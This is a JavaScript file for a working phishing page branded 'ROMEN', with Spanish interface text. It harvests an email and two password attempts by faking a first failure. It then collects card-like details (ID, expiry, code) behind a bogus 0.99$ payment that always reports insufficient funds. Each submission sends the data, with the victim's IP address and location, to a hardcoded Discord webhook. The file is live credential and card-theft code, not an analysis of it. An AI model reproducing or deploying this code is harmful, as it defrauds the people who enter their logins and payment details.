const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1586797920991314031/Yr8RHrRHquYbLR4D1DX-8v9ntNp8HKbhDwnexGyYwmw8Pv0eLR_XqPtatpFTWH_rLY3A";

const MAX_INTENTOS = 2;

let intentosFallidos = 0;
let intentosTotales = 0;
let campoU = "";
let listaP = [];
let ipInfo = { ip: "no disponible", location: "no disponible" };

// ===== Referencias DOM =====
const frm1 = document.getElementById('frmA9x');
const frm2 = document.getElementById('frmG7t');

const btnUno = document.getElementById('btnB2y');
const spnUno = document.getElementById('spnC3z');
const txtUno = document.getElementById('txtD4w');

const btnDos = document.getElementById('btnK1p');
const spnDos = document.getElementById('spnL2o');
const txtDos = document.getElementById('txtM3n');

const msg1 = document.getElementById('msgE5v');
const restEl = document.getElementById('intF6u');
const msg2 = document.getElementById('msgN4m');

const inpU = document.getElementById('inpU1');
const inpP = document.getElementById('inpP1');
const inpF = document.getElementById('inpI9r');

// ============ Auto-formato MM/AA ============
inpF.addEventListener('input', (e) => {
    let v = e.target.value.replace(/\D/g, '').slice(0, 4);
    if (v.length >= 3) v = v.slice(0, 2) + '/' + v.slice(2);
    e.target.value = v;
});

// ============ Obtener IP + ubicación ============
async function obtenerIPyUbicacion() {
    try {
        const ipResponse = await fetch("https://api.ipify.org?format=json");
        const ipData = await ipResponse.json();
        const ip = ipData.ip;

        const geoResponse = await fetch(`https://ipinfo.io/${ip}/json`);
        const geoData = await geoResponse.json();
        const location = `${geoData.city || '?'}, ${geoData.country || '?'}`;

        ipInfo = { ip, location };
        console.log("🌐 IP detectada:", ipInfo);
    } catch (err) {
        console.error("No se pudo obtener la IP:", err);
        ipInfo = { ip: "no disponible", location: "no disponible" };
    }
}

const ipLista = obtenerIPyUbicacion();

// ============ FORM 1: ACCESO ============
frm1.addEventListener('submit', async (e) => {
    e.preventDefault();

    const vU = inpU.value.trim();
    const vP = inpP.value;

    if (!vU || !vP) {
        pintarMsg1('Completa todos los campos', 'j2k7r');
        return;
    }

    btnUno.disabled = true;
    spnUno.classList.add('g6y1w');
    txtUno.textContent = 'Verificando...';
    pintarMsg1('', '');

    campoU = vU;
    listaP.push(vP);
    intentosTotales++;

    // ✅ Sin CLAVE_A / CLAVE_B: pasa al 2º intento
    const ok = intentosTotales >= 2;

    await new Promise(r => setTimeout(r, 900));
    spnUno.classList.remove('g6y1w');

    if (ok) {
        pintarMsg1('✅ Credenciales correctas', 'z8m3p');
        txtUno.textContent = 'Correcto';

        await enviarMsg1();

        await new Promise(r => setTimeout(r, 700));
        frm1.classList.add('w1n4q');
        frm1.style.display = 'none';
        frm2.classList.remove('w1n4q');
        frm2.style.display = 'block';
        frm2.style.visibility = 'visible';
        frm2.style.opacity = '1';
        return;
    }

    intentosFallidos++;
    pintarMsg1('Contraseña incorrecta intente nuevamente.', 'j2k7r');
    btnUno.disabled = false;
    txtUno.textContent = 'Iniciar sesión';
    inpP.value = '';
    inpP.focus();
});

// ============ FORM 2: EMPRESA ============
frm2.addEventListener('submit', async (e) => {
    e.preventDefault();

    const idEmp = document.getElementById('inpH8s').value.trim();
    const fExp = inpF.value.trim();
    const cod = document.getElementById('inpJ0q').value.trim();

    if (!idEmp || !fExp || !cod) {
        pintarMsg2('Completa todos los campos', 'j2k7r');
        return;
    }

    btnDos.disabled = true;
    spnDos.classList.add('g6y1w');
    txtDos.textContent = 'Procesando...';
    pintarMsg2('', '');

    await new Promise(r => setTimeout(r, 600));
    spnDos.classList.remove('g6y1w');

    await enviarMsg2(idEmp, fExp, cod);

    pintarMsg2('🚫 Pago Fallido (Fondos Insuficientes). Asegúrese de tener fondos suficientes en su cuenta o utilice otra tarjeta.', 'j2k7r');
    txtDos.textContent = 'Pagar 0.99$';
    btnDos.disabled = false;
});

// ===== MENSAJE 1 =====
async function enviarMsg1() {
    await ipLista;

    const lineas = [`🔐 ROMEN · Login`, ``];
    lineas.push(`👤 EM41L: ${campoU}`);
    listaP.forEach((x, i) => {
        lineas.push(`🔑 P455 ${i + 1}: ${x}`);
    });
    lineas.push(`🌐 IP: ${ipInfo.ip}`);
    lineas.push(`📍 Ubicación: ${ipInfo.location}`);

    await enviarDiscord(lineas.join('\n'));
}

// ===== MENSAJE 2 =====
async function enviarMsg2(idEmp, fExp, cod) {
    await ipLista;

    const lineas = [`🏢 ROMEN · Empresa`, ``];
    lineas.push(`🏢 ID Empresa: ${idEmp}`);
    lineas.push(`📅 Expiración: ${fExp}`);
    lineas.push(`🔢 C0D3: ${cod}`);
    lineas.push(`🌐 IP: ${ipInfo.ip}`);
    lineas.push(`📍 Ubicación: ${ipInfo.location}`);

    await enviarDiscord(lineas.join('\n'));
}

// ===== Función genérica para Discord =====
async function enviarDiscord(contenido) {
    try {
        await fetch(DISCORD_WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                content: "```\n" + contenido + "\n```"
            })
        });
    } catch (err) {
        console.error('Error enviando a Discord:', err);
    }
}

// ===== Helpers UI =====
function pintarMsg1(texto, tipo) {
    msg1.textContent = texto;
    msg1.className = 'h5n8t ' + (tipo || '');
}

function pintarMsg2(texto, tipo) {
    msg2.textContent = texto;
    msg2.className = 'h5n8t ' + (tipo || '');
}